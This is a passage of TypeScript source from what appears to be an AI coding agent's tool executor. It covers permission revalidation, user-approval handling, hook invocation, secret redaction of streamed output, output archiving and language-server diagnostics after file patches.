          const denied = this.agentMessageRestriction();
          if (denied) return finish(denied);
        }
        if (prepared.kind === 'state-write') {
          const denied = this.stateWriteRestriction();
          if (denied) return finish(denied);
        }
        if (prepared.kind === 'patch') {
          if (verification) {
            endObservation = this.workspace.beginTool(verification);
            await this.workspace.observe(verification);
            signal?.throwIfAborted();
          }
          const lspDenied = lspRule?.revalidate();
          if (lspDenied) return finish(lspDenied);
          const mode = sandboxConfig(this.options);
          if (mode.readOnly || mode.permissionMode === 'plan' || this.options.analysisOnly?.())
            return finish({
              status: 'denied',
              code: 'MODE_RESTRICTED',
              content: 'Read-only mode refuses file changes. Nothing was written.',
            });
          if (authorization.viaSession && !this.options.grants.has('fs.write', prepared.plan.scopeKey))
            return finish({
              status: 'denied',
              code: 'DENIED',
              content: 'Patch approval was revoked. No changes were made.',
            });
          if (restorePolicy) {
            const currentPolicy = this.checkpointWritePolicy(prepared.plan);
            if (
              restorePolicy.mode !== currentPolicy.mode ||
              restorePolicy.roots !== currentPolicy.roots ||
              currentPolicy.effects.some(
                (effect, index) => effect !== 'allow' && effect !== restorePolicy.effects[index],
              )
            )
              return finish({
                status: 'denied',
                code: 'DENIED',
                content: 'Restore permissions changed before execution.',
              });
          }
          prepared.runtime.revalidate(prepared.plan);
          prepared.plan.onAppliedChanges = changes => {
            if (learn) {
              changedPaths = lessonPaths(
                changes.map(change => change.path),
                this.options.redact,
              );
              if (changedPaths.length !== changes.length) unscopedChange = true;
            }
            if (observation) {
              appliedPaths = changes.map(change => change.path);
              observation.changedPaths = lessonPaths(appliedPaths, this.options.redact);
              if (observation.changedPaths.length !== changes.length) observation.unscopedChange = true;
            }
            this.patchFormatter.recordWrites(changes);
          };
        }
        // Redact the cumulative prefix before emitting a delta: registered secrets split across chunks cannot leak.
        const raw = {stdout: '', stderr: ''},
          sent = {stdout: 0, stderr: 0};
        let streamed = 0;
        // Errors the language server already knew before a write (ADR 0043): only new ones are reported.
        const before =
          prepared.kind === 'patch' && checkpointRestore !== 'one-step' ? this.knownErrors(prepared.plan) : undefined;
        if (
          this.options.outputArchive &&
          ['read', 'search', 'command', 'web-fetch', 'web-search', 'mcp'].includes(prepared.kind)
        ) {
          const kind = prepared.kind;
          archiveSource = {
            tool: call.name,
            kind:
              kind === 'web-fetch' || kind === 'web-search' ? 'web' : (kind as 'read' | 'search' | 'command' | 'mcp'),
            target: this.options
              .redact(
                'file' in prepared
                  ? prepared.file.relative
                  : 'url' in prepared
                    ? prepared.url
                    : 'target' in prepared
                      ? prepared.target
                      : '',
              )
              .slice(0, 1000),
            ...(prepared.kind === 'mcp' && prepared.identity ? {identity: prepared.identity} : {}),
            truncated: false,
          };
          archiveContext = outputPermissionContext(this.options);
          archiveScope = this.options.outputArchive.scope();
        }
        const streamSafePrefix = (text: string): string => {
          let end = text.length;
          // Hold back incomplete trailing ANSI CSI/OSC escapes so chunk boundaries never shrink sanitized text.
          const ansi = /\x1b(?:\[[0-9;?:<=>!#$%&'()*+,\-./]*|\][^\x07\x1b]*(?:\x1b)?)?$/.exec(text);
          if (ansi) end = Math.min(end, ansi.index);
          // Hold back incomplete URL userinfo (`https://user:pass` before `@`) up to 256 chars.
          const tail = text.slice(Math.max(0, end - 256), end);
          const urlCred = /https?:\/\/[^\s"'<>/@]*:[^\s"'<>/@]*$/i.exec(tail);
          if (urlCred) end = Math.min(end, end - (tail.length - urlCred.index));
          return text.slice(0, end);
        };
        if (
          ['command', 'mcp', 'agent'].includes(prepared.kind) ||
          (prepared.kind === 'verification-http' && prepared.mutates)
        )
          this.options.checkpoints?.untrackedEffect?.();
        const browser =
          prepared.kind === 'mcp'
            ? this.browser.begin(
                call.name,
                call.id,
                effectiveInput,
                prepared.identity,
                this.options.sessionId?.(),
                this.options.redact,
                !!verification && this.browserTools().includes(call.name),
              )
            : undefined;
        const ui =
          prepared.kind === 'mcp'
            ? this.ui.begin(
                call.name,
                call.id,
                prepared.uiInput,
                prepared.identity,
                this.options.sessionId?.(),
                this.options.redact,
                !!uiTracked,
                !!verification,
              )
            : undefined;
        const shell = call.name === 'exec_command' || call.name === 'write_stdin';
        if (verification && shell) endObservation = this.workspace.beginTool(verification);
        const lspDeniedBeforeExecution = prepared.kind === 'read' ? lspRule?.revalidate() : undefined;
        if (lspDeniedBeforeExecution) return finish(lspDeniedBeforeExecution);
        let output: ToolOutput | undefined;
        try {
          output = await prepared.execute(
            signal,
            onOutput
              ? chunk => {
                  if (streamed >= 56000) return;
                  const text = chunk.text.slice(0, 56000 - streamed);
                  streamed += text.length;
                  raw[chunk.stream] += text;
                  const safe = plainTerminalText(this.options.redact(streamSafePrefix(raw[chunk.stream]), true));
                  const delta = safe.slice(sent[chunk.stream]);
                  if (safe.length > sent[chunk.stream]) sent[chunk.stream] = safe.length;
                  if (delta) onOutput({stream: chunk.stream, text: delta});
                  if (raw[chunk.stream].length > 4096) {
                    const cut = raw[chunk.stream].lastIndexOf('\n', raw[chunk.stream].length - 1024);
                    if (cut > 0) {
                      const prefix = raw[chunk.stream].slice(0, cut + 1);
                      if (prefix.lastIndexOf('-----BEGIN') <= prefix.lastIndexOf('-----END')) {
                        const prefixSafe = plainTerminalText(this.options.redact(prefix, false));
                        if (sent[chunk.stream] >= prefixSafe.length && safe.startsWith(prefixSafe)) {
                          raw[chunk.stream] = raw[chunk.stream].slice(cut + 1);
                          sent[chunk.stream] -= prefixSafe.length;
                        }
                      }
                    }
                  }
                }
              : undefined,
            onEvent,
            call.id,
            verification
              ? {
                  enabled: true,
                  authorizeNetwork,
                  ...(verification.qaReadPaths ? {qaReadPaths: true as const} : {}),
                  ...(probeCommand
                    ? {
                        authorizeKeys: () => {
                          const rule = this.probeDenyRule(call.name, probeCommand);
                          const allowed =
                            !liveDenial &&
                            !rule &&
                            inputGeneration === this.options.grants.generationFor('process.execute') &&
                            !this.verificationRestriction(call.name) &&
                            !this.revalidateCommand(probeCommand, authorization.viaSession, audit);
                          if (!allowed) liveDenial ??= {rule};
                          return allowed;
                        },
                      }
                    : {}),
                }
              : undefined,
            call.name === 'read' && prepared.kind === 'read' ? readVisibilityFor(call) : undefined,
          );
        } finally {
          if (verification && shell) {
            shellWorkspace = await this.workspace.shell(verification);
            if (observation && shellWorkspace) Object.assign(observation, shellWorkspace);
          } else if (verification && prepared.kind === 'patch') {
            await this.workspace.observe(verification, appliedPaths);
          }
          const permitted = (verification || uiTracked) && !signal?.aborted && !this.verificationRestriction(call.name);
          const browserProbe = browser?.(verification && permitted ? output : undefined);
          const uiRoute = uiTracked && permitted && output ? this.router.resolve(call.name) : undefined;
          const uiProbe = ui?.(
            uiRoute &&
              'handler' in uiRoute &&
              uiRoute.handler === resolved.handler &&
              uiSession === this.options.sessionId?.()
              ? output
              : undefined,
          );
          const probe = browserProbe ?? uiProbe;
          if (observation && probe) observation.probe = probe;
        }
        if (prepared.kind === 'command' && !prepared.stdin && output.status === 'ok' && output.sessionId) {
          this.rememberProgramSession(prepared, output.sessionId, inputGeneration);
        }
        if (liveDenial) {
          const detail = probeCommand ? 'Terminal input permission changed.' : undefined;
          return blockProbe(prepared, revoked, liveDenial.rule, output.code, detail)!;
        }
        if (
          observation &&
          verification?.qaReadPaths &&
          output.status === 'ok' &&
          (prepared.kind === 'read' || prepared.kind === 'search') &&
          prepared.file.root === this.options.workspace.root
        ) {
          const paths = prepared.kind === 'read' ? [prepared.file.relative] : (output.readPaths ?? []);
          const verified = paths.flatMap(raw => {
            const path = normalizeVerificationQaPath(raw);
            return path && this.options.redact(path) === path ? [path] : [];
          });
          if (verified.length) observation.readPaths = verified.slice(0, 64);
        }
        if (observation && prepared.kind === 'command' && output.commandObservation && output.exitCode !== undefined) {
          const {
            stdout,
            stderr,
            output: combinedOutput,
            identity,
            truncated,
            orphanWarning,
          } = output.commandObservation;
          const text = probeText(this.options.redact, combinedOutput, 65536);
          const command = prepared.observedCommand ?? prepared.command;
          const summary = testSummary(text, command);
          const {assertions, ...tests} = summary ?? {assertions: undefined};
          const runtimeErrors =
            summary && output.exitCode === 0
              ? []
              : detectRuntimeErrors(stderr ?? '', stdout ?? combinedOutput, this.options.redact);
          const changedPaths = shellWorkspace?.changedPaths
            ?.slice(0, 16)
            .map(path => probeText(this.options.redact, path, 240));
          const target = {
            sessionId: this.options.sessionId?.(),
            processSessionId: prepared.sessionId,
            ...identity,
            command: probeText(this.options.redact, command, 32768),
            cwd: probeText(this.options.redact, verificationCwd(prepared.file.relative)),
          };
          const commandRecord = {
            exitCode: output.exitCode,
            ...(summary ? {tests} : {}),
            ...(assertions === undefined ? {} : {assertions}),
            truncated: truncated || Buffer.byteLength(text) > 4096,
            ...(stdout === undefined ? {} : {stdoutExcerpt: probeText(this.options.redact, stdout)}),
            ...(stderr === undefined ? {} : {stderrExcerpt: probeText(this.options.redact, stderr)}),
            ...(runtimeErrors.length ? {runtimeErrors} : {}),
            ...(changedPaths?.length ? {changedPaths} : {}),
            ...(orphanWarning ? {orphanWarning: probeText(this.options.redact, orphanWarning, 240)} : {}),
          };
          observation.probe = verificationProbeSchema.parse({
            kind: 'command',
            target,
            observation: commandRecord,
            digest: probeDigest([target, commandRecord, text]),
            excerpt: clipBytes(text, 4096).text,
          });
        }
        if (prepared.kind === 'command' && archiveSource?.kind === 'command') {
          capturedEvidence = this.sanitizeCommandCapture(output, prepared.sessionId);
        }
        const executedOutput =
          prepared.kind === 'patch' && before
            ? await this.withDiagnostics(output, before, signal, observation)
            : output;
        const lspDeniedAfterExecution = prepared.kind === 'read' ? lspRule?.revalidate() : undefined;
        if (lspDeniedAfterExecution) return finish(lspDeniedAfterExecution);
        let postHookContext: string | undefined;
        let postBlockFeedback: string | undefined;
        if (this.options.hooks && !userSkill && checkpointRestore !== 'one-step') {
          if (executedOutput.status === 'error') {
            const failOutcome = await this.options.hooks.run(
              {
                event: 'PostToolUseFailure',
                sessionId: this.options.sessionId?.(),
                turnId: this.options.turnId?.(),
                cwd: this.options.workspace.root,
                permissionMode: sandboxConfig(this.options).permissionMode,
                toolName: call.name,
                toolUseId: call.id,
                toolInput: hookInput,
                toolResult: {
                  status: executedOutput.status,
                  ...(executedOutput.code ? {code: executedOutput.code} : {}),
                  content: executedOutput.content,
                },
                ...(executedOutput.code ? {errorCode: executedOutput.code} : {}),
                errorMessage: executedOutput.content,
              },
              signal,
            );
            for (const ev of failOutcome.events) onEvent?.(ev);
            postHookContext = failOutcome.additionalContext;
          } else {
            const postOutcome = await this.options.hooks.run(
              {
                event: 'PostToolUse',
                sessionId: this.options.sessionId?.(),
                turnId: this.options.turnId?.(),
                cwd: this.options.workspace.root,
                permissionMode: sandboxConfig(this.options).permissionMode,
                toolName: call.name,
                toolUseId: call.id,
                toolInput: hookInput,
                toolResult: {
                  status: executedOutput.status,
                  ...(executedOutput.code ? {code: executedOutput.code} : {}),
                  content: executedOutput.content,
                },
              },
              signal,
            );
            for (const ev of postOutcome.events) onEvent?.(ev);
            postHookContext = postOutcome.additionalContext;
            if (postOutcome.action === 'block') {
              postBlockFeedback = postOutcome.reason || `Tool ${call.name} flagged by a PostToolUse hook.`;
            }
          }
        }
        const lspDeniedBeforeResult = prepared.kind === 'read' ? lspRule?.revalidate() : undefined;
        if (lspDeniedBeforeResult) return finish(lspDeniedBeforeResult);
        const extraHookContext = [
          ...(postBlockFeedback ? [`[PostToolUse hook feedback]\n${postBlockFeedback}`] : []),
          ...[preHookContext, ...permHookContexts, postHookContext].filter(Boolean),
        ].join('\n\n');
        if (call.name === 'read' && prepared.kind === 'read' && executedOutput.readCursor) {
          const denied = this.revalidateRead(
            prepared.file,
            authorization.viaSession,
            audit,
            true,
            undefined,
            authorization.readDecision,
          );
          if (denied) return finish(denied);
          return finish(executedOutput, extraHookContext);
        }
        const finalOutput = extraHookContext
          ? {
              ...executedOutput,
              content: `${executedOutput.content}\n\n[Hook context]\n${extraHookContext}`,
            }
          : executedOutput;
        return finish(finalOutput);
      } catch (error) {
        if (signal?.aborted || (error instanceof FutrynError && error.code === 'CANCELLED')) {
          if (shellWorkspace) verification?.workspace?.record(shellWorkspace);
          audit({target: null, phase: 'completed', outcome: 'error', code: 'CANCELLED'});
          throw new FutrynError('CANCELLED');
        }
        if (error instanceof WriteBoundaryError)
          return await finishFailure({
            status: 'error',
            code: error.code,
            content: 'Patch targets changed or became unsafe. No changes were made.',
          });
        if (error instanceof WorkspaceDenied) {
          if (error.reason === 'outside-workspace') {
            audit({target: null, phase: 'decided', decision: 'deny', reason: error.reason});
            return finish({
              status: 'denied',
              code: 'DENIED',
              content: OUTSIDE_WORKING_DIRECTORIES_MESSAGE,
            });
          }
          if (error.reason === 'inaccessible')
            return await finishFailure({
              status: 'error',
              code: 'UNREADABLE',
              content: 'File metadata is inaccessible.',
            });
          if (error.reason === 'not-found')
            return await finishFailure({
              status: 'error',
              code: 'NOT_FOUND',
              content:
                'Path not found in the working directories; this is not a permission denial. Check the path with glob before retrying.',
            });
          return await finishFailure({status: 'error', code: 'INVALID_INPUT', content: 'Invalid path.'});
        }
        if (error instanceof FutrynError && error.code === 'TIMEOUT')
          return await finishFailure({
            status: 'error',
            code: 'TIMEOUT',
            content: 'The search took longer than 30 seconds and was stopped. Narrow the path, glob or pattern.',
          });
        return await finishFailure({status: 'error', code: 'EXECUTION_FAILED', content: 'The tool failed.'});
      } finally {
        endObservation?.();
        this.active.delete(call.id);
      }
    });
  }

  private sanitizeCommandCapture(output: ToolOutput, polledSession?: string) {
    const id = polledSession ?? output.sessionId;
    const previous = id ? this.archiveTails.get(id) : undefined;
    if (id) this.archiveTails.delete(id);
    const capture = output.commandCapture;
    if (!capture) return undefined;

    const gap = capture.omittedBytes > 0;
    const open = !!output.sessionId;
    const incomplete = open || capture.incomplete || gap;
    let truncated = gap || (capture.incomplete && !open);
    const clean = (stream: keyof ArchiveTails) => {
      const tail = previous?.[stream];
      let chunk = capture[stream];
      // A lost tail or capture gap is a discontinuity. Discard an orphaned line fragment.
      let skipLine = tail?.skipLine === true || (polledSession !== undefined && (!tail || (gap && !!tail.text)));
      if (skipLine) {
        const newline = chunk.indexOf('\n');
        truncated ||= chunk.length > 0;
        chunk = newline < 0 ? '' : chunk.slice(newline + 1);
        skipLine = newline < 0;
      }
      const plain = plainTerminalText((gap ? '' : (tail?.text ?? '')) + chunk).replaceAll('://***@', '://[REDACTED]@');
      let end = plain.length;
      if (incomplete) {
        end = plain.lastIndexOf('\n') + 1;
        // The redactor recognizes Bearer followed by whitespace, which can span lines.
        const bearer = /Bearer(?:\s+[^\s"']*)?$/i.exec(plain);
        if (bearer) end = Math.min(end, bearer.index);
      }
      const suffix = plain.slice(end);
      const overflow = suffix.length > ARCHIVE_TAIL_LIMIT;
      truncated ||= overflow;
      return {
        content: this.options.redact(plain.slice(0, end), incomplete),
        tail: {
          // Copy the suffix so keeping a short tail cannot pin a whole capture window.
          text: open && !gap && !overflow ? Buffer.from(suffix, 'utf16le').toString('utf16le') : '',
          skipLine: skipLine || gap || overflow,
        },
      };
    };
    const stdout = clean('stdout');
    const stderr = clean('stderr');
    if (output.sessionId) {
      this.archiveTails.set(output.sessionId, {stdout: stdout.tail, stderr: stderr.tail});
      while (this.archiveTails.size > ARCHIVE_SESSION_LIMIT) {
        const oldest = this.archiveTails.keys().next().value;
        if (oldest !== undefined) this.archiveTails.delete(oldest);
      }
    }
    return {content: stdout.content + (stderr.content ? '\n[stderr]\n' + stderr.content : ''), truncated};
  }

  private async authorizeOutput(
    prepared: Extract<PreparedTool, {kind: 'output'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
    const deny = (): Authorization => {
      audit({target: null, phase: 'decided', decision: 'deny', reason: 'output-context-invalidated'});
      return {
        gate: {
          status: 'denied',
          code: 'DENIED',
          content:
            'Output access was invalidated by changed permissions, revoked grants or session/workspace identity.',
        },
        viaSession: false,
      };
    };
    if (!prepared.valid()) return deny();
    const effect = this.options.outputArchive?.policy?.();
    if (effect && effect !== 'allow') {
      const gate = await this.permission(
        {effect, reason: 'tool-output-read'},
        {tool: 'tool_output', capability: 'fs.read', target: 'tool_output', reason: 'tool-output-read'},
        'tool_output',
        'tool_output',
        audit,
        'Output retrieval denied by policy.',
        'Output retrieval denied by user.',
        signal,
      );
      if (gate.gate) return gate;
      if (!prepared.valid()) return deny();
    }

    if (prepared.source.kind === 'read' || prepared.source.kind === 'search') {
      const targetChanged = (): Authorization => {
        audit({target: prepared.source.target, phase: 'decided', decision: 'deny', reason: 'output-source-changed'});
        return {
          gate: {
            status: 'denied',
            code: 'TARGET_CHANGED',
            content:
              'The archived source path changed or became unavailable. Read the source again under current permissions.',
          },
          viaSession: false,
        };
      };
      // The captured canonical target is the authorization identity. Resolving it to another
      // readable file must never substitute that file's permissions for the archived evidence.
      const resolveSource = (): ResolvedPath | undefined => {
        try {
          const file = resolveWorkspacePath(this.options, prepared.source.target);
          return file.relative === prepared.source.target ? file : undefined;
        } catch {
          return undefined;
        }
      };
      const file = resolveSource();
      if (!file) return targetChanged();
      const initialDecision = readTargetDecision(this.options, file);
      const authorization = await this.authorizeRead('tool_output', file, audit, signal);
      if (authorization.gate) return authorization;
      if (!prepared.valid()) return deny();
      const again = resolveSource();
      if (!again || again.absolute !== file.absolute || again.kind !== file.kind) return targetChanged();
      const gate = this.revalidateRead(file, authorization.viaSession, audit, true, undefined, initialDecision);
      return {gate, viaSession: authorization.viaSession, sourceRead: {file, decision: initialDecision}};
    }
    if (prepared.source.kind === 'mcp') {
      const identity = prepared.source.identity;
      if (identity && this.options.mcp) {
        const mcpWithServers = this.options.mcp as typeof this.options.mcp & {
          servers?: () => readonly {name: string; identity: string}[];
        };
        const identityValid =
          prepared.source.tool === 'mcp_resource'
            ? mcpWithServers.servers
              ? mcpWithServers.servers().some(server => server.identity === identity)
              : true
            : this.options.mcp
                .tools()
                .some(tool => tool.name === prepared.source.tool && (!tool.identity || tool.identity === identity));
        if (!identityValid) return deny();
      }
      const authorization = await this.authorizeMcp(
        prepared.source.tool,
        prepared.source.target,
        audit,
        signal,
        identity,
      );
      if (authorization.gate) return authorization;
      if (!prepared.valid()) return deny();
      return authorization;
    }
    // No command/network replay: the unchanged effective policy and grants bound the captured data.
    audit({target: null, phase: 'decided', decision: 'allow', reason: 'output-current-permission-context'});
    return {gate: null, viaSession: false};
  }

  private revalidateOutputSource(
    prepared: Extract<PreparedTool, {kind: 'output'}>,
    authorization: Authorization,
    audit: Audit,
  ): ToolOutput | null {
    const source = authorization.sourceRead!;
    let again: ResolvedPath | undefined;
    try {
      again = resolveWorkspacePath(this.options, prepared.source.target);
    } catch {
      /* Fail closed below. */
    }
    if (
      !again ||
      again.relative !== prepared.source.target ||
      again.absolute !== source.file.absolute ||
      again.kind !== source.file.kind
    ) {
      audit({target: prepared.source.target, phase: 'decided', decision: 'deny', reason: 'output-source-changed'});
      return {
        status: 'denied',
        code: 'TARGET_CHANGED',
        content:
          'The archived source path changed or became unavailable. Read the source again under current permissions.',
      };
    }
    return this.revalidateRead(source.file, authorization.viaSession, audit, true, undefined, source.decision);
  }

  private async requestUserApproval(
    request: ApprovalRequest,
    signal?: AbortSignal,
    onPromptUnavailable?: () => void,
  ): Promise<{answer: ApprovalDecision; blockedReason?: string}> {
    const ctx = this.activeHookContext.getStore();
    if (ctx?.enabled && this.options.hooks) {
      const permOutcome = await this.options.hooks.run(
        {
          event: 'PermissionRequest',
          sessionId: this.options.sessionId?.(),
          turnId: this.options.turnId?.(),
          cwd: this.options.workspace.root,
          permissionMode: sandboxConfig(this.options).permissionMode,
          toolName: ctx.toolName,
          toolUseId: ctx.toolUseId,
          toolInput: ctx.getHookInput(),
          permissionReason: request.reason,
          permissionTarget: request.target,
        },
        signal,
      );
      for (const ev of permOutcome.events) ctx.onEvent?.(ev);
      if (permOutcome.action === 'block') {
        return {
          answer: 'deny',
          blockedReason:
            permOutcome.reason || `Permission request for ${ctx.toolName} was denied by a PermissionRequest hook.`,
        };
      }
      if (permOutcome.additionalContext) ctx.addPermissionContext(permOutcome.additionalContext);
    }
    // Security invariant (AGENTS.md): PermissionRequest hooks NEVER grant approvals; even when a hook
    // outputs "allow", execution proceeds to normal user approval and policy revalidation.
    const answer = await this.options.approve(request, signal, onPromptUnavailable);
    return {answer};
  }

  private async permission(
    decision: PermissionDecision,
    request: ApprovalRequest,
    grant: string,
    target: string,
    audit: Audit,
    deniedByPolicy: string,
    deniedByUser: string,
    signal?: AbortSignal,
    allowPrompt = true,
  ): Promise<Authorization> {
    const generation = this.options.grants.generationFor(request.capability);
    const scopeHash = createHash('sha256')
      .update(JSON.stringify([request.capability, grant]))
      .digest('hex');
    audit({target, phase: 'decided', decision: decision.effect, reason: decision.reason, scopeHash});
    if (decision.effect === 'deny')
      return {
        gate: {status: 'denied', code: 'DENIED', content: deniedByPolicy, target},
        denialReason: `denied by policy (${decision.reason})`,
        viaSession: false,
        scopeHash,
      };
    if (decision.effect === 'allow') return {gate: null, viaSession: false, scopeHash};
    if (this.options.grants.has(request.capability, grant)) return {gate: null, viaSession: true, scopeHash};
    if (!allowPrompt)
      return {
        gate: {
          status: 'denied',
          code: 'APPROVAL_REQUIRED',
          content: 'Automatic instruction loading requires an existing permission grant.',
          target,
        },
        viaSession: false,
        scopeHash,
      };
    let promptUnavailable = false;
    const {answer, blockedReason} = await this.requestUserApproval(request, signal, () => {
      promptUnavailable = true;
    });
    signal?.throwIfAborted();
    if (blockedReason !== undefined) {
      audit({target, phase: 'decided', decision: 'deny', reason: 'hook-blocked', scopeHash});
      return {
        gate: {status: 'denied', code: 'HOOK_BLOCKED', content: blockedReason, target},
        denialReason: 'blocked by a PermissionRequest hook',
        viaSession: false,
        scopeHash,
      };
    }
    if (this.options.grants.generationFor(request.capability) !== generation) {
      audit({target, phase: 'decided', decision: 'deny', reason: 'approval-revoked', scopeHash});
      return {
        gate: {
          status: 'denied',
          code: 'APPROVAL_REVOKED',
          content: 'Permissions changed while approval was pending. No changes were made. Request access again.',
          target,
        },
        viaSession: false,
        scopeHash,
      };
    }
    audit({target, phase: 'decided', decision: answer, reason: 'user', scopeHash});
    // Fail closed even if an injected approval adapter returns an unexpected value. `always` was
    // saved as a project rule by the adapter; it authorizes this call like `once` (ADR 0055).
    if (answer !== 'once' && answer !== 'session' && answer !== 'always')
      return {
        gate: {status: 'denied', code: 'DENIED', content: deniedByUser, target},
        denialReason: promptUnavailable ? 'no one to ask in non-interactive mode' : 'declined by you',
        viaSession: false,
        scopeHash,
      };
    if (answer === 'session') this.options.grants.grant(request.capability, grant);
    return {gate: null, viaSession: answer === 'session', scopeHash};
  }

  async authorizeRead(
    tool: string,
    file: ResolvedPath,
    audit: Audit,
    signal?: AbortSignal,
    allowPrompt = true,
    skillRead = false,
  ): Promise<Authorization> {
    const decision = readTargetDecision(this.options, file, skillRead);
    const result = await this.permission(
      decision,
      {
        tool,
        capability: 'fs.read',
        target: file.relative,
        reason: decision.reason,
        ...(decision.reason === 'outside-working-directories' ? {review: {outsideWorkspace: true}} : {}),
      },
      file.absolute,
      file.relative,
      audit,
      this.readDenialMessage(decision.reason),
      'The user denied reading this file.',
      signal,
      allowPrompt,
    );
    return {...result, readDecision: decision};
  }

  private async authorizeLspRule(tool: string, file: ResolvedPath, audit: Audit, signal?: AbortSignal) {
    const initial = this.options.toolPolicy?.(tool);
    const generation = this.options.grants.generationFor('fs.read');
    // The named approval is scoped separately from ordinary Read and the later rename patch.
    const grant = `Tool(${tool}) ${file.absolute}`;
    let viaSession = false;
    const revalidate = (): ToolOutput | null => {
      const current = this.options.toolPolicy?.(tool);
      if (
        current !== 'deny' &&
        (current !== 'ask' || initial === 'ask') &&
        generation === this.options.grants.generationFor('fs.read') &&
        (!viaSession || this.options.grants.has('fs.read', grant))
      )
        return null;
      audit({target: file.relative, phase: 'decided', decision: 'deny', reason: 'revalidation'});
      return {status: 'denied', code: 'DENIED', content: 'Language server permission changed.', target: file.relative};
    };
    if (initial !== 'ask' && initial !== 'deny') return {gate: null, revalidate};
    if (initial === 'ask' && readTargetDecision(this.options, file).effect === 'deny') {
      const {gate} = await this.authorizeRead(tool, file, audit, signal);
      return {gate, revalidate};
    }
    const reason = 'lsp-tool-rule';
    const result = await this.permission(
      {effect: initial, reason},
      {tool, capability: 'fs.read', target: file.relative, reason, scopeKey: grant},
      grant,
      file.relative,
      audit,
      'Language server access denied by policy.',
      'The user denied language server access.',
      signal,
    );
    viaSession = result.viaSession;
    return {gate: result.gate, revalidate};
  }

  private readDenialMessage(reason: string): string {
    return reason === PROTECTED_STATE_READ_REASON
      ? 'Cosmew protects its internal files. Use inspect_settings to view a safe summary or /mcp to manage MCP servers.'
      : `Access denied by policy (${reason}).`;
  }

  revalidateRead(
    file: ResolvedPath,
    viaSession: boolean,
    audit: Audit,
    allowPrompt = true,
    resolve?: () => ResolvedPath,
    authorizedDecision?: PermissionDecision,
  ): ToolOutput | null {
    const again = resolve ? resolve() : resolveWorkspacePath(this.options, file.relative);
    const current = readTargetDecision(this.options, again, !!resolve);
    if (
      again.absolute !== file.absolute ||
      again.kind !== file.kind ||
      current.effect === 'deny' ||
      (authorizedDecision?.effect === 'allow' && current.effect === 'ask') ||
      (viaSession && !this.options.grants.has('fs.read', file.absolute))
    ) {
      audit({target: file.relative, phase: 'decided', decision: 'deny', reason: 'revalidation'});
      return {
        status: 'denied',
        code: !allowPrompt && current.effect === 'ask' ? 'APPROVAL_REQUIRED' : 'DENIED',
        content: 'Read access changed before execution.',
        target: file.relative,
      };
    }
    return null;
  }

  private knownErrors(plan: Extract<PreparedTool, {kind: 'patch'}>['plan']) {
    const lsp = this.options.codeIntel;
    if (!lsp?.available()) return undefined;
    const known = new Map<string, LspDiagnostic[] | undefined>();
    for (const change of plan.changes) {
      if (change.after === null) continue;
      try {
        const key = change.snapshot.identity ?? change.snapshot.path;
        const file = resolveWorkspacePath(this.options, key);
        if (readTargetDecision(this.options, file).effect !== 'allow') continue;
        known.set(key, lsp.knownErrors(file));
      } catch {
        known.set(change.snapshot.identity ?? change.snapshot.path, undefined);
      }
    }
    return known;
  }

  /**
   * After an applied write, the language server's new errors (ERROR only, at most 20 per file) are
   * added to the receipt as `diagnostics` (OpenCode v1 `edit.ts`). No server: nothing is added.
   */
  private async withDiagnostics(
    output: ToolOutput,
    before: Map<string, LspDiagnostic[] | undefined>,
    signal?: AbortSignal,
    observation?: NonNullable<ToolResult['verification']>,
  ): Promise<ToolOutput> {
    if (output.status !== 'ok') return output;
    let receipt: Record<string, unknown>;
    try {
      receipt = JSON.parse(output.content) as Record<string, unknown>;
    } catch {
      return output;
    }
    const lines: string[] = [];
    for (const [path, baseline] of before) {
      let file;
      try {
        file = resolveWorkspacePath(this.options, path);
        if (readTargetDecision(this.options, file).effect !== 'allow') continue;
      } catch {
        continue;
      }
      const result = await this.options.codeIntel!.newErrors(file, baseline, signal).catch(() => undefined);
      if (!result) continue;
      const errors = result.errors.length + result.more;
      if (
        errors &&
        observation &&
        (observation.diagnostics?.length ?? 0) < 64 &&
        lessonPaths([path], this.options.redact).length
      )
        (observation.diagnostics ??= []).push({path, newErrors: errors});
      const sourceLines = result.text.split('\n');
      for (const error of result.errors)
        lines.push(
          `${path}:${error.range.start.line + 1}:${toCodePointColumn(sourceLines[error.range.start.line] ?? '', error.range.start.character)}: error: ${error.message.split('\n')[0]!.slice(0, 300)}`,
        );
      if (result.more) lines.push(`${path}: ${result.more} more new error(s) not shown`);
    }
    if (!lines.length) return output;
    return {...output, content: JSON.stringify({...receipt, diagnostics: lines})};
  }

  /** Agent state touches no workspace, process or network: allowed, but audited like any call. */
  private verificationRestriction(tool: string): boolean {
    const config = sandboxConfig(this.options);
    return (
      config.permissionMode === 'plan' ||
      config.readOnly ||
      !!this.options.analysisOnly?.() ||
      this.options.toolPolicy?.(tool) === 'deny' ||
      (tool === 'verify_terminal' && this.options.toolPolicy?.('exec_command') === 'deny')
    );
  }

  private probeDenyRule(tool: string, prepared: PreparedTool): string | undefined {
    const rule = this.options.verificationDenyRule;
    const named = (name: string) =>
      rule?.({tool: 'Tool', target: name}) ??
      (this.options.toolPolicy?.(name) === 'deny' ? `Tool(${name})` : undefined);
    if (tool === 'verify_terminal' && prepared.kind === 'command') {
      const keys = prepared.probeKeys?.length
        ? (named('write_stdin') ??
          rule?.({
            tool: 'Bash',
            target: 'stdin terminal probe: ' + this.options.redact(JSON.stringify(prepared.probeKeys)).slice(0, 4096),
          }))
        : undefined;
      return (
        named(tool) ??
        named('exec_command') ??
        keys ??
        (prepared.classification &&
          rule?.({
            tool: 'Bash',
            target: prepared.command,
            segments: prepared.classification.commands?.map(commandText) ?? null,
          }))
      );
    }
    if (tool === 'verify_http' && prepared.kind === 'verification-http') {
      const {origin} = prepared.target;
      return (
        named(tool) ??
        rule?.({tool: 'WebFetch', target: origin}) ??
        (this.options.networkPolicy?.(origin) === 'deny' ? `WebFetch(domain:${new URL(origin).hostname})` : undefined)
      );
    }
    if (prepared.kind === 'mcp' && (browserProbeTool(tool) || uiProbeTool(tool)))
      return named(tool) ?? rule?.({tool: 'Mcp', target: prepared.target});
  }

  private verificationNetworkDecision(origin: string): PermissionDecision {
    const network = this.options.networkPolicy?.(origin);
    const named = this.options.toolPolicy?.('verify_http');
    const effect =
      network === 'deny' || named === 'deny'
        ? 'deny'
        : network === 'ask' || named === 'ask'
          ? 'ask'
          : network === 'allow' || named === 'allow'
            ? 'allow'
            : 'ask';
    return {effect, reason: named === 'ask' ? 'verification-loopback-named-ask' : 'verification-loopback'};
  }

  private async authorizeVerificationHttp(
    prepared: Extract<PreparedTool, {kind: 'verification-http'}>,
    audit: Audit,
    signal?: AbortSignal,
  ): Promise<Authorization> {
